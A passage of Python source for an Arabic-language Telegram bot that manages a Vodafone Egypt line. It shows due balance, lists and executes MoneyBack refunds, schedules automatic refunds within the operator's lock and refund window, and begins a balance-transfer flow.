        drop_addons=None,
    )
    text = (
        ("✅ " if ok else "❌ ")
        + "نتيجة إلغاء الباقة\n"
        + "━━━━━━━━━━━━━━━━━━\n"
        + f"الباقة: {sub.get('name') or '—'}\n"
        + msg
        + "\n━━━━━━━━━━━━━━━━━━\n"
        + "افتح اشتراكاتك للتأكيد من تحديث فودافون."
    )
    await send_message(
        update,
        user_id,
        text,
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("📦 اشتراكاتك", callback_data="line_subs")],
                [back_button("sec_line")],
            ]
        ),
    )


async def action_line_due(update: Update, user_id: int) -> None:
    """الرصيد المستحق / المديونية، بشكل منظم وبدون إضافات."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user
    result = await get_due_balance(user["access_token"], user["phone"])
    if not result.get("success"):
        await send_message(
            update,
            user_id,
            "💳 الرصيد المستحق\n━━━━━━━━━━━━━━━━━━\n❌ " + str(result.get("message", "تعذر جلب الرصيد المستحق.")),
            InlineKeyboardMarkup([[back_button("sec_line")]]),
        )
        return

    due = result.get("due")
    due_value = float(due or 0.0)
    credit = result.get("credit")
    has_due = due_value > 0

    lines = [
        "💳 الرصيد المستحق",
        "━━━━━━━━━━━━━━━━━━",
        "الحالة: " + ("⚠️ عليك مبلغ مستحق" if has_due else "✅ مفيش مديونية عليك"),
        "",
        "المبلغ المستحق:",
        f"   {fmt_money(due_value)} ج.م",
    ]
    if credit is not None:
        lines.extend(
            [
                "",
                "الرصيد الحالي:",
                f"   {fmt_money(credit)} ج.م",
            ]
        )
    lines.extend(["", "━━━━━━━━━━━━━━━━━━", "المصدر: فودافون usageConsumptionReport / Negative Balance"])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup([[back_button("sec_line")]]))


class MBButton(InlineKeyboardButton):
    """
    زرار MoneyBack ملوّن (Bot API 9.4): primary/success/danger.
    PTB 21 مش بيدعم style أصلاً، فبنضيفه في to_dict بأمان — والعميل القديم
    بيتجاهله ويعرض الزرار عادي (نفس فكرة ColoredButton في بوت MoneyBack).
    """

    __slots__ = ("_mb_style",)

    def __init__(self, text: str, callback_data: str = "", style: Optional[str] = None):
        super().__init__(text=text, callback_data=callback_data)
        self._mb_style = style

    def to_dict(self, recursive: bool = True) -> Dict[str, Any]:
        try:
            data = super().to_dict(recursive=recursive)
        except TypeError:
            # توافق مع إصدارات PTB القديمة اللي to_dict مش بياخد recursive
            data = super().to_dict()
        if self._mb_style in ("primary", "success", "danger"):
            data["style"] = self._mb_style
        return data


def mb_btn(text: str, callback_data: str, style: Optional[str] = None) -> MBButton:
    return MBButton(text=text, callback_data=callback_data, style=style)


def _mb_eta_bookable(req: Dict[str, Any], eta: Optional[datetime]) -> bool:
    """هل الباقة هتكون لسه داخل مدة الـ7 أيام وقت انتهاء القفل؟"""
    if not eta:
        return False
    slot_at = parse_moneyback_slot(mb_eta_slot_key(eta))
    deadline = mb_window_deadline(req.get("event_date"))
    return bool(slot_at and deadline and deadline >= slot_at)


def _mb_amount_text(req: Dict[str, Any]) -> str:
    amount = req.get("amount")
    return f"{fmt_money(amount)} ج.م" if amount is not None else "—"


def _mb_short_title(req: Dict[str, Any], limit: int = 32) -> str:
    desc = str(req.get("description") or "حركة").strip()
    tag = " 🔁 تحويل" if req.get("is_transfer") else ""
    return f"{desc[:limit]}{tag}"


def _mb_window_text(req: Dict[str, Any]) -> str:
    """سطر مدة الاسترجاع: آخر موعد مسموح أو منتهية."""
    deadline = req.get("window_deadline") or ""
    if not deadline:
        dt = mb_window_deadline(req.get("event_date"))
        deadline = dt.strftime("%Y-%m-%d %H:%M") if dt else ""
    if not deadline:
        return ""
    dt = _mb_parse_dt(deadline)
    if dt and now_cairo() > dt:
        return f"⌛ انتهت مدة الاسترجاع ({deadline})"
    return f"⏳ متاح لحد {deadline}"


def _mb_request_line(req: Dict[str, Any], index: int) -> str:
    status = mb_status_label(req.get("status") or "")
    source = req.get("source") or "—"
    date_text = str(req.get("event_date") or "")[:16] or "—"
    window = _mb_window_text(req)
    extra = f"\n   {window}" if window else ""
    return (
        f"{index}) {req.get('request_key')} — {_mb_amount_text(req)}\n"
        f"   📅 {date_text}\n"
        f"   🏷️ {_mb_short_title(req)}\n"
        f"   📡 المصدر: {source}\n"
        f"   🔄 الحالة: {status}{extra}"
    )


async def _mb_load(update: Update, user_id: int, force: bool = False) -> Dict[str, Any]:
    result = await get_moneyback_requests(user_id, force=force)
    if not result.get("requests") and result.get("message"):
        await send_message(
            update, user_id, result["message"], InlineKeyboardMarkup([[back_button("sec_line")]])
        )
    return result


async def action_moneyback(update: Update, user_id: int) -> None:
    """
    زرار MoneyBack الرئيسي — نسخة نظيفة من آلية السكربت:
    رصيد/حد الماني باك + حالة الـ30 يوم + الباقات المؤهلة داخل مدة الـ7 أيام
    + حجز تلقائي على أول موعد متاح، بدون أي نجوم أو خطوط بولد زيادة.
    """
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    data = await get_moneyback_requests(user_id, force=True)
    requests = mb_dedupe_requests(data.get("requests") or [])
    eligible = [r for r in requests if r.get("status") == MB_STATUS_ELIGIBLE]
    scheduled = [r for r in requests if r.get("status") == MB_STATUS_SCHEDULED]
    refunded = [r for r in requests if r.get("status") == MB_STATUS_REFUNDED]

    bal = await get_moneyback_balance(user["access_token"], user["phone"])
    mb_limit = bal.get("moneyback")
    cooldown = mb_refund_state(
        user_id,
        user["phone"],
        cap_available=mb_limit if isinstance(mb_limit, (int, float)) else None,
    )
    eta = cooldown.get("next_at") if cooldown.get("active") else None
    live = [r for r in eligible if mb_within_window(r.get("event_date"))]

    lines = [
        "💸 MoneyBack",
        "━━━━━━━━━━━━━━━━━━",
        f"⬅️ الخط: `{mask_phone(user['phone'])}`",
        "",
        mb_refund_state_text(cooldown),
    ]
    if bal.get("source") == "report" and isinstance(bal.get("report_used"), (int, float)):
        lines.append(f"📊 المستخدم من التقرير: {fmt_money(bal.get('report_used'))} ج.م")

    lines.append("━━━━━━━━━━━━━━━━━━")
    if live:
        lines.append("📦 باقات مؤهلة للاسترجاع دلوقتي:")
        for req in live[:3]:
            lines.append(
                f"• {_mb_short_title(req, 34)} — {_mb_amount_text(req)}\n"
                f"  🧾 {req['request_key']} — 📅 {mb_format_12h_ar(req.get('event_date'))}\n"
                f"  {_mb_window_text(req)}"
            )
    elif eligible:
        lines.append("⌛ الباقات المؤهلة خرجت من مدة الاسترجاع (7 أيام).")
        lines.append("فودافون مش بتقبل استرجاع الباقة بعد 7 أيام من تاريخ العملية.")
    else:
        lines.append("ℹ️ مفيش باقة مؤهلة للاسترجاع في السجل الحالي.")

    bookable = [r for r in live if _mb_eta_bookable(r, eta)]
    if cooldown.get("active") and bookable:
        lines.append(
            f"📅 أول موعد مسموح للاسترجاع: {mb_format_12h_ar(eta)}\n"
            f"📦 الباقة المتاحة للحجز وقتها: {_mb_short_title(bookable[0], 34)}"
        )

    lines.append(
        f"📄 الطلبات: {len(requests)} | ✅ مؤهل: {len(eligible)} | "
        f"📅 محجوز: {len(scheduled)} | 💸 مسترجع: {len(refunded)}"
    )
    if data.get("warning"):
        lines.append(str(data["warning"]))
    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("⬇️ اختار العملية ⬇️")

    rows: List[List[InlineKeyboardButton]] = []
    if cooldown.get("active") and bookable:
        rows.append(
            [
                mb_btn(
                    f"📅 احجز في أول موعد متاح ({_mb_short_title(bookable[0], 16)})",
                    f"mb:eta:{bookable[0]['request_key']}",
                    "success",
                )
            ]
        )
    rows.extend(
        [
            [mb_btn("🔎 استعلام عن الطلبات", "mb:list:0", "primary")],
            [mb_btn("♻️ استرجاع طلب", "mb:refund", "success")],
            [mb_btn("📅 حجز استرجاع باقة", "mb:book", "primary")],
            [mb_btn("🗓️ حجوزاتي", "mb:bookings", "primary")],
            [back_button("sec_line")],
        ]
    )
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_mb_list(update: Update, user_id: int, page: int = 0) -> None:
    """الزرار 1: استعلام — كل الطلبات في قايمة واحدة."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    data = await get_moneyback_requests(user_id)
    requests = data.get("requests") or []

    if not requests:
        text = (
            "📄 *طلبات MoneyBack*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "ℹ️ مفيش طلبات ماني باك ظاهرة خلال آخر 30 يوم."
        )
        if data.get("warning"):
            text += f"\n\n{data['warning']}"
        await send_message(
            update,
            user_id,
            text,
            InlineKeyboardMarkup(
                [[InlineKeyboardButton("🔄 تحديث", callback_data="mb:list:0")], [back_button("mb:home")]]
            ),
        )
        return

    per_page = 5
    total_pages = max(1, (len(requests) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    chunk = requests[page * per_page : page * per_page + per_page]

    lines = [
        "📄 *طلبات MoneyBack*",
        "━━━━━━━━━━━━━━━━━━",
        f"الصفحة {page + 1}/{total_pages} — إجمالي {len(requests)} طلب",
        "",
    ]
    for i, req in enumerate(chunk, start=page * per_page + 1):
        lines.append(_mb_request_line(req, i))
        lines.append("")

    cooldown = data.get("cooldown") or mb_refund_state(user_id, user["phone"])
    if cooldown.get("active"):
        lines.append(
            f"⛔ قفل الـ30 يوم: باقي *{cooldown.get('remaining_text')}* "
            f"— مؤهل من *{mb_format_12h_ar(cooldown.get('next_at'))}*"
        )
        lines.append(
            f"📊 المتاح: *{fmt_money(cooldown.get('cap_available'))}* ج.م "
            f"من *{fmt_money(cooldown.get('cap_total'))}* ج.م"
        )
        lines.append("")
    if data.get("warning"):
        lines.append(data["warning"])

    nav: List[InlineKeyboardButton] = []
    if page > 0:
        nav.append(InlineKeyboardButton("⬅️ السابق", callback_data=f"mb:list:{page - 1}"))
    if page + 1 < total_pages:
        nav.append(InlineKeyboardButton("التالي ➡️", callback_data=f"mb:list:{page + 1}"))
    rows = []
    if nav:
        rows.append(nav)
    rows.append([InlineKeyboardButton("🔎 استرجاع طلب", callback_data="mb:refund")])
    rows.append([back_button("mb:home")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_mb_refund(update: Update, user_id: int) -> None:
    """الزرار 2: استرجاع — بينفّذ لو مؤهل، ولو لأ بيوضح السبب والموعد."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    data = await get_moneyback_requests(user_id)
    requests = data.get("requests") or []
    eligible = [r for r in requests if r.get("status") == MB_STATUS_ELIGIBLE]
    live = [r for r in eligible if mb_within_window(r.get("event_date"))]
    expired = [r for r in eligible if not mb_within_window(r.get("event_date"))]
    others = [
        r
        for r in requests
        if r.get("status") in (MB_STATUS_SCHEDULED, MB_STATUS_UNDER_REVIEW, MB_STATUS_PENDING)
    ]
    not_eligible = [r for r in requests if r.get("status") == MB_STATUS_NOT_ELIGIBLE]

    lines = ["♻️ *استرجاع MoneyBack*", "━━━━━━━━━━━━━━━━━━"]
    rows: List[List[InlineKeyboardButton]] = []

    cooldown = data.get("cooldown") or mb_refund_state(user_id, user["phone"])
    if cooldown.get("active"):
        lines.append(mb_refund_state_text(cooldown))
        eta = cooldown.get("next_at")
        if live:
            lines.append("")
            lines.append(f"📦 *باقات لسه صالحة بعد القفل ({len(live)}):*")
            for req in live[:4]:
                lines.append(
                    f"• *{_mb_short_title(req, 32)}* — *{_mb_amount_text(req)}*\n"
                    f"  🧾 `{req['request_key']}` — {_mb_window_text(req)}"
                )
            bookable = [r for r in live if _mb_eta_bookable(r, eta)]
            if bookable:
                rows.append(
                    [
                        mb_btn(
                            "📅 احجز في أول موعد متاح (تلقائي)",
                            f"mb:eta:{bookable[0]['request_key']}",
                            "success",
                        )
                    ]
                )
            else:
                lines.append(
                    "\n⏳ مفيش باقة ضمن مدة الـ7 أيام هتكون صالحة بعد القفل. "
                    "اشترِ باقة جديدة قبل انتهاء القفل."
                )
        else:
            lines.append("\nℹ️ مفيش باقة صالحة للاسترجاع بعد القفل حاليًا.")
        lines.append("\n⏳ تقدر تحجز استرجاع من «📅 حجز استرجاع باقة».")
        rows.append([mb_btn("📅 حجز استرجاع باقة", "mb:book", "primary")])
    elif live:
        lines.append("اختار الطلب اللي عايز تسترجعه 👇")
        for req in live[:6]:
            lines.append(
                f"• *{_mb_short_title(req, 34)}* — *{_mb_amount_text(req)}*\n"
                f"  🧾 `{req['request_key']}` — 📅 {mb_format_12h_ar(req.get('event_date'))}\n"
                f"  {_mb_window_text(req)}"
            )
            rows.append(
                [
                    mb_btn(
                        f"♻️ استرداد الآن: {_mb_short_title(req, 20)} ({_mb_amount_text(req)})",
                        f"mb:do:{req['request_key']}",
                        "success",
                    )
                ]
            )
    else:
        lines.append("ℹ️ مفيش طلب مؤهل للاسترجاع دلوقتي.")
        if expired:
            lines.append("")
            lines.append("⌛ *باقات خرجت من مدة الاسترجاع (7 أيام):*")
            for req in expired[:3]:
                info = get_moneyback_refund_status(user_id, req["request_key"])
                lines.append(
                    f"• `{req['request_key']}` — *{_mb_amount_text(req)}*\n"
                    f"  {info.get('reason', '')}"
                )

    if others:
        lines.append("\n⏳ *طلبات مش جاهزة للتنفيذ:*")
        for req in others[:4]:
            info = get_moneyback_refund_status(user_id, req["request_key"])
            when = (
                f" — الموعد: {mb_format_12h_ar(info['expected_at'])}"
                if info.get("expected_at")
                else ""
            )
            lines.append(
                f"• `{req['request_key']}` — {mb_status_label(req['status'])}\n"
                f"  السبب: {info.get('reason', '—')}{when}"
            )

    if not_eligible:
        lines.append("\n🚫 *غير مؤهلة حسب فودافون:*")
        for req in not_eligible[:3]:
            lines.append(f"• `{req['request_key']}` — {_mb_short_title(req)}")
        lines.append("فودافون راجعة `RefundableFlag=N` للحالات دي، ومفيش موعد استرجاع متوقع.")

    if data.get("warning"):
        lines.append(f"\n{data['warning']}")

    rows.append([mb_btn("🔄 تحديث", "mb:refund", "primary")])
    rows.append([back_button("mb:home")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_mb_do(update: Update, user_id: int, request_key: str) -> None:
    info = get_moneyback_refund_status(user_id, request_key)
    if not info.get("success"):
        await answer_callback(update, "❌ الطلب غير موجود.", alert=True)
        await action_mb_refund(update, user_id)
        return
    req = info["request"]
    if not info.get("can_refund"):
        await answer_callback(update, "❌ الطلب مش مؤهل.", alert=True)
        await action_mb_refund(update, user_id)
        return
    await show_confirm(
        update,
        user_id,
        "استرجاع MoneyBack",
        (
            f"🧾 الطلب: `{request_key}`\n"
            f"🏷️ {_mb_short_title(req, 60)}\n"
            f"💰 المبلغ: *{_mb_amount_text(req)}*\n"
            f"⏳ {_mb_window_text(req) or 'داخل مدة الاسترجاع'}\n"
            "⚠️ الاسترجاع بيلغي الخدمة/الباقة المرتبطة بالحركة."
        ),
        f"mb:ok:{request_key}",
        "mb:refund",
    )


@single_flight("mb_refund")
async def action_mb_ok(update: Update, user_id: int, request_key: str) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    result = await perform_moneyback_refund(user_id, request_key)
    rows = [
        [InlineKeyboardButton("🔎 استعلام", callback_data="mb:list:0")],
        [back_button("mb:home")],
    ]
    await send_message(
        update,
        user_id,
        result.get("message", "❌ فشل الاسترجاع."),
        InlineKeyboardMarkup(rows),
    )


async def action_mb_book(update: Update, user_id: int) -> None:
    """الزرار 3: حجز استرجاع باقة — بيعرض بس الباقات اللي مدة استرجاعها تسمح."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    data = await get_moneyback_requests(user_id)
    requests = data.get("requests") or []
    eligible = [r for r in requests if r.get("status") == MB_STATUS_ELIGIBLE]
    active = [
        b
        for b in mb_list_bookings(user_id, active_only=True)
        if _mb_same_msisdn(b.get("msisdn"), user["phone"])
    ]

    lines = ["📅 *حجز استرجاع باقة*", "━━━━━━━━━━━━━━━━━━"]
    rows: List[List[InlineKeyboardButton]] = []

    cooldown = data.get("cooldown") or mb_refund_state(user_id, user["phone"])
    eta = cooldown.get("next_at") if cooldown.get("active") else None
    if cooldown.get("active"):
        lines.append(mb_refund_state_text(cooldown))
        lines.append(
            f"\n📌 الحجز هيبدأ من *{mb_format_12h_ar(eta)}* "
            "(بعد نهاية قفل الـ30 يوم)."
        )
        lines.append("")

    bookable = [
        r for r in eligible if mb_within_window(r.get("event_date")) and (not eta or _mb_eta_bookable(r, eta))
    ]
    skipped = [r for r in eligible if r not in bookable]

    if bookable:
        lines.append("اختار الباقة اللي عايز تحجز استرجاعها 👇")
        for req in bookable[:6]:
            lines.append(
                f"• *{_mb_short_title(req, 34)}* — *{_mb_amount_text(req)}*\n"
                f"  🧾 `{req['request_key']}` — {_mb_window_text(req)}"
            )
            rows.append(
                [
                    mb_btn(
                        f"📅 {_mb_short_title(req, 18)} • {_mb_amount_text(req)}",
                        f"mb:pkg:{req['request_key']}",
                        "primary",
                    )
                ]
            )
    else:
        lines.append("ℹ️ مفيش باقة مؤهلة للحجز دلوقتي.")

    if skipped:
        lines.append("")
        lines.append("⌛ *باقات مينفعش تتحجز (خارج مدة الـ7 أيام):*")
        for req in skipped[:3]:
            deadline = mb_window_deadline(req.get("event_date"))
            lines.append(
                f"• `{req['request_key']}` — *{_mb_amount_text(req)}* — "
                f"آخر موعد {deadline.strftime('%Y-%m-%d %H:%M') if deadline else '—'}"
            )

    if active:
        lines.append(f"\n🗓️ عندك *{len(active)}* حجز نشط. تقدر تعدّلهم أو تلغيهم من حجوزاتي.")

    if data.get("warning"):
        lines.append(f"\n{data['warning']}")

    rows.append([mb_btn("🗓️ حجوزاتي", "mb:bookings", "primary")])
    rows.append([back_button("mb:home")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_mb_eta(update: Update, user_id: int, request_key: str) -> None:
    """
    حجز تلقائي على أول موعد بعد انتهاء قفل الـ30 يوم (نفس آلية بوت MoneyBack):
    الموعد = next_at + دقيقتين، بشرط إنه لسه داخل مدة الاسترجاع (7 أيام).
    """
    info = get_moneyback_refund_status(user_id, request_key)
    if not info.get("success"):
        await answer_callback(update, "❌ الطلب غير موجود.", alert=True)
        await action_moneyback(update, user_id)
        return
    req = info["request"]
    if req.get("status") != MB_STATUS_ELIGIBLE:
        await answer_callback(update, "❌ الطلب مش مؤهل للحجز.", alert=True)
        await action_mb_refund(update, user_id)
        return

    cooldown = info.get("cooldown") or {}
    if not cooldown.get("active"):
        # القفل خلص — نروح لاختيار موعد عادي.
        await action_mb_pkg(update, user_id, request_key)
        return

    eta = cooldown.get("next_at")
    slot_key = mb_eta_slot_key(eta)
    slot_at = parse_moneyback_slot(slot_key)
    deadline = mb_window_deadline(req.get("event_date"))
    if not slot_at or not deadline or slot_at > deadline:
        await send_message(
            update,
            user_id,
            (
                "⌛ *مينفعش تحجز الباقة دي تلقائيًا*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"⏰ أول موعد متاح بعد القفل: *{mb_format_12h_ar(eta)}*\n"
                f"⌛ آخر موعد للاسترجاع: *{deadline.strftime('%Y-%m-%d %H:%M') if deadline else '—'}*\n\n"
                f"ℹ️ مدة الاسترجاع {MB_REFUND_WINDOW_DAYS} أيام من تاريخ العملية، "
                "فالباقة دي هتكون خارج المدة وقت انتهاء القفل."
            ),
            InlineKeyboardMarkup([[back_button("mb:refund")]]),
        )
        return

    await send_message(
        update,
        user_id,
        (
            "📅 *تأكيد الحجز التلقائي*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🧾 الطلب: `{request_key}`\n"
            f"🏷️ {_mb_short_title(req, 60)}\n"
            f"💰 المبلغ: *{_mb_amount_text(req)}*\n"
            f"⏳ القفل ينتهي: *{mb_format_12h_ar(eta)}*\n"
            f"📅 موعد التنفيذ: *{mb_format_12h_ar(slot_at)}*\n"
            f"⌛ آخر موعد للاسترجاع: *{deadline.strftime('%Y-%m-%d %H:%M')}*\n\n"
            "⚙️ البوت هينفّذ الاسترجاع تلقائيًا في الموعد ده."
        ),
        InlineKeyboardMarkup(
            [
                [mb_btn("✅ تأكيد الحجز التلقائي", f"mb:bookok:{request_key}:{slot_key}", "success")],
                [back_button("mb:refund")],
            ]
        ),
    )


async def action_mb_pkg(update: Update, user_id: int, request_key: str) -> None:
    info = get_moneyback_refund_status(user_id, request_key)
    if not info.get("success"):
        await answer_callback(update, "❌ الطلب غير موجود.", alert=True)
        await action_mb_book(update, user_id)
        return
    req = info["request"]
    has_ref = bool(req.get("enc_product_id")) or bool(req.get("is_transfer"))
    if req.get("status") != MB_STATUS_ELIGIBLE or not has_ref:
        await answer_callback(update, "❌ الباقة مش مؤهلة للحجز.", alert=True)
        await action_mb_book(update, user_id)
        return

    cooldown = info.get("cooldown") or mb_refund_state(user_id, req.get("msisdn") or "")
    slots = get_moneyback_slot_options(
        not_before=cooldown.get("next_at") if cooldown.get("active") else None,
        not_after=mb_window_deadline(req.get("event_date")),
    )
    if not slots:
        await send_message(
            update,
            user_id,
            (
                "⌛ *مفيش مواعيد داخل مدة الاسترجاع*\n"
                "━━━━━━━━━━━━━━━━━━\n"
                f"🧾 الطلب: `{request_key}`\n"
                f"⏰ آخر موعد للاسترجاع: *{_mb_window_text(req) or '—'}*\n"
                f"ℹ️ فودافون بتسمح بالاسترجاع خلال {MB_REFUND_WINDOW_DAYS} أيام من تاريخ العملية."
            ),
            InlineKeyboardMarkup([[back_button("mb:book")]]),
        )
        return

    rows: List[List[InlineKeyboardButton]] = []
    row: List[InlineKeyboardButton] = []
    for slot in slots:
        row.append(
            InlineKeyboardButton(
                slot["label"],
                callback_data=f"mb:slot:{request_key}:{slot['key']}",
            )
        )
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([back_button("mb:book")])

    note = ""
    if cooldown.get("active"):
        note = (
            f"\n⛔ قفل الـ30 يوم شغال — أول موعد متاح *{mb_format_12h_ar(cooldown.get('next_at'))}*"
            f" (باقي {cooldown.get('remaining_text')}).\n"
        )

    await send_message(
        update,
        user_id,
        (
            "📅 *اختار ميعاد الاسترجاع*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🧾 الطلب: `{request_key}`\n"
            f"🏷️ {_mb_short_title(req, 60)}\n"
            f"💰 المبلغ: *{_mb_amount_text(req)}*"
            f"{note}\n"
            "⚙️ الحجز بيتنفّذ تلقائيًا بواسطة البوت في الميعاد المحدد."
        ),
        InlineKeyboardMarkup(rows),
    )


async def action_mb_slot(update: Update, user_id: int, request_key: str, slot_key: str) -> None:
    slot_at = parse_moneyback_slot(slot_key)
    if not slot_at:
        await answer_callback(update, "❌ ميعاد غير صحيح.", alert=True)
        await action_mb_pkg(update, user_id, request_key)
        return
    req = mb_get_request(user_id, request_key)
    if not req:
        await answer_callback(update, "❌ الطلب غير موجود.", alert=True)
        await action_mb_book(update, user_id)
        return
    await send_message(
        update,
        user_id,
        (
            "📅 *تأكيد حجز الاسترجاع*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🧾 الطلب: `{request_key}`\n"
            f"🏷️ {_mb_short_title(req, 60)}\n"
            f"💰 المبلغ: *{_mb_amount_text(req)}*\n"
            f"📅 الموعد: *{mb_format_12h_ar(slot_at)}*\n\n"
            "✅ تقدر تعدّل الميعاد أو تلغي الحجز قبل التنفيذ."
        ),
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("✅ تأكيد الحجز", callback_data=f"mb:bookok:{request_key}:{slot_key}")],
                [back_button("mb:book")],
            ]
        ),
    )


@single_flight("mb_book")
async def action_mb_bookok(
    update: Update, user_id: int, request_key: str, slot_key: str
) -> None:
    result = book_moneyback_refund(user_id, request_key, slot_key)
    rows = [
        [InlineKeyboardButton("🗓️ حجوزاتي", callback_data="mb:bookings")],
        [back_button("mb:home")],
    ]
    await send_message(
        update, user_id, result.get("message", "❌ فشل الحجز."), InlineKeyboardMarkup(rows)
    )


async def action_mb_bookings(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    bookings = [
        b
        for b in mb_list_bookings(user_id)
        if _mb_same_msisdn(b.get("msisdn"), user["phone"])
    ]
    lines = ["🗓️ *حجوزات MoneyBack*", "━━━━━━━━━━━━━━━━━━"]
    rows: List[List[InlineKeyboardButton]] = []
    if not bookings:
        lines.append("ℹ️ مفيش حجوزات لحد دلوقتي.")
    else:
        for booking in bookings[:8]:
            status_label = MB_BOOKING_STATUS_LABELS.get(
                booking.get("status") or "", booking.get("status") or ""
            )
            lines.append(
                f"• `{booking.get('id')}` — {status_label}\n"
                f"  🧾 {_mb_short_title(booking)}\n"
                f"  💰 {_mb_amount_text(booking)}\n"
                f"  📅 {mb_format_12h_ar(booking.get('scheduled_at'))}"
            )
            if booking.get("status") == "SCHEDULED":
                rows.append(
                    [
                        InlineKeyboardButton(
                            "✏️ تعديل", callback_data=f"mb:edit:{booking['id']}"
                        ),
                        InlineKeyboardButton(
                            "❌ إلغاء", callback_data=f"mb:cancel:{booking['id']}"
                        ),
                    ]
                )
    rows.append([InlineKeyboardButton("🔄 تحديث", callback_data="mb:bookings")])
    rows.append([back_button("mb:home")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_mb_edit(update: Update, user_id: int, booking_id: str) -> None:
    booking = mb_get_booking(user_id, booking_id)
    if not booking or booking.get("status") != "SCHEDULED":
        await answer_callback(update, "❌ الحجز غير قابل للتعديل.", alert=True)
        await action_mb_bookings(update, user_id)
        return

    edit_cooldown = mb_refund_state(user_id, booking.get("msisdn") or "")
    slots = get_moneyback_slot_options(
        not_before=edit_cooldown.get("next_at") if edit_cooldown.get("active") else None
    )
    rows: List[List[InlineKeyboardButton]] = []
    row: List[InlineKeyboardButton] = []
    for slot in slots:
        row.append(
            InlineKeyboardButton(
                slot["label"],
                callback_data=f"mb:reslot:{booking_id}:{slot['key']}",
            )
        )
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([back_button("mb:bookings")])
    await send_message(
        update,
        user_id,
        (
            "✏️ *تعديل ميعاد الحجز*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🗓️ الحجز: `{booking_id}`\n"
            f"📅 الميعاد الحالي: *{mb_format_12h_ar(booking.get('scheduled_at'))}*\n\n"
            "اختار الميعاد الجديد 👇"
        ),
        InlineKeyboardMarkup(rows),
    )


async def action_mb_reslot(
    update: Update, user_id: int, booking_id: str, slot_key: str
) -> None:
    result = reschedule_moneyback_booking(user_id, booking_id, slot_key)
    await send_message(
        update,
        user_id,
        result.get("message", "❌ فشل تعديل الحجز."),
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("🗓️ حجوزاتي", callback_data="mb:bookings")],
                [back_button("mb:home")],
            ]
        ),
    )


async def action_mb_cancel(update: Update, user_id: int, booking_id: str) -> None:
    booking = mb_get_booking(user_id, booking_id)
    if not booking or booking.get("status") != "SCHEDULED":
        await answer_callback(update, "❌ الحجز غير قابل للإلغاء.", alert=True)
        await action_mb_bookings(update, user_id)
        return
    await send_message(
        update,
        user_id,
        (
            "⚠️ *تأكيد إلغاء الحجز*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🗓️ الحجز: `{booking_id}`\n"
            f"🧾 {_mb_short_title(booking)}\n"
            f"📅 {mb_format_12h_ar(booking.get('scheduled_at'))}\n\n"
            "بعد الإلغاء الطلب هيرجع مؤهل وتقدر تحجزه من جديد."
        ),
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("✅ نعم، الغِ الحجز", callback_data=f"mb:cancelok:{booking_id}")],
                [back_button("mb:bookings")],
            ]
        ),
    )


@single_flight("mb_cancel")
async def action_mb_cancelok(update: Update, user_id: int, booking_id: str) -> None:
    result = cancel_moneyback_booking(user_id, booking_id)
    await send_message(
        update,
        user_id,
        result.get("message", "❌ فشل إلغاء الحجز."),
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("🗓️ حجوزاتي", callback_data="mb:bookings")],
                [back_button("mb:home")],
            ]
        ),
    )


async def action_mb_exec(update: Update, user_id: int, index: int) -> None:
    """توافق خلفي مع الأزرار القديمة (mb_exec:index) قبل تحديث الشاشة."""
    services = ctx_get(user_id, "mb_services") or []
    user = get_user(user_id)
    if not user or index >= len(services):
        await answer_callback(update, "الرسالة قديمة، افتح MoneyBack من جديد.", alert=True)
        await action_moneyback(update, user_id)
        return
    enc_id = str(services[index].get("enc_product_id") or services[index].get("id") or "")
    match = next(
        (r for r in mb_list_requests(user_id) if r.get("enc_product_id") == enc_id),
        None,
    )
    if not match:
        await answer_callback(update, "الطلب غير موجود، اعمل تحديث.", alert=True)
        await action_moneyback(update, user_id)
        return
    await action_mb_do(update, user_id, match["request_key"])


# ---------------- تحويل الرصيد ----------------
async def start_transfer(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    set_state(user_id, "transfer_receiver")
    await send_message(
        update, user_id,
        "➡️ *تحويل رصيد*\n━━━━━━━━━━━━━━━━━━\nابعت رقم المستلم (11 رقم):",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_transfer_receiver(update: Update, user_id: int, text: str) -> None:
    ok, phone_or_err = validate_phone(text)
    if not ok:
        await send_message(update, user_id, phone_or_err, InlineKeyboardMarkup([[cancel_button()]]))
        return
    set_state(user_id, "transfer_amount", receiver=phone_or_err)
    await send_message(
        update, user_id,
        f"📱 المستلم: `{phone_or_err}`\n💰 ابعت المبلغ بالجنيه (مثال: 10):",
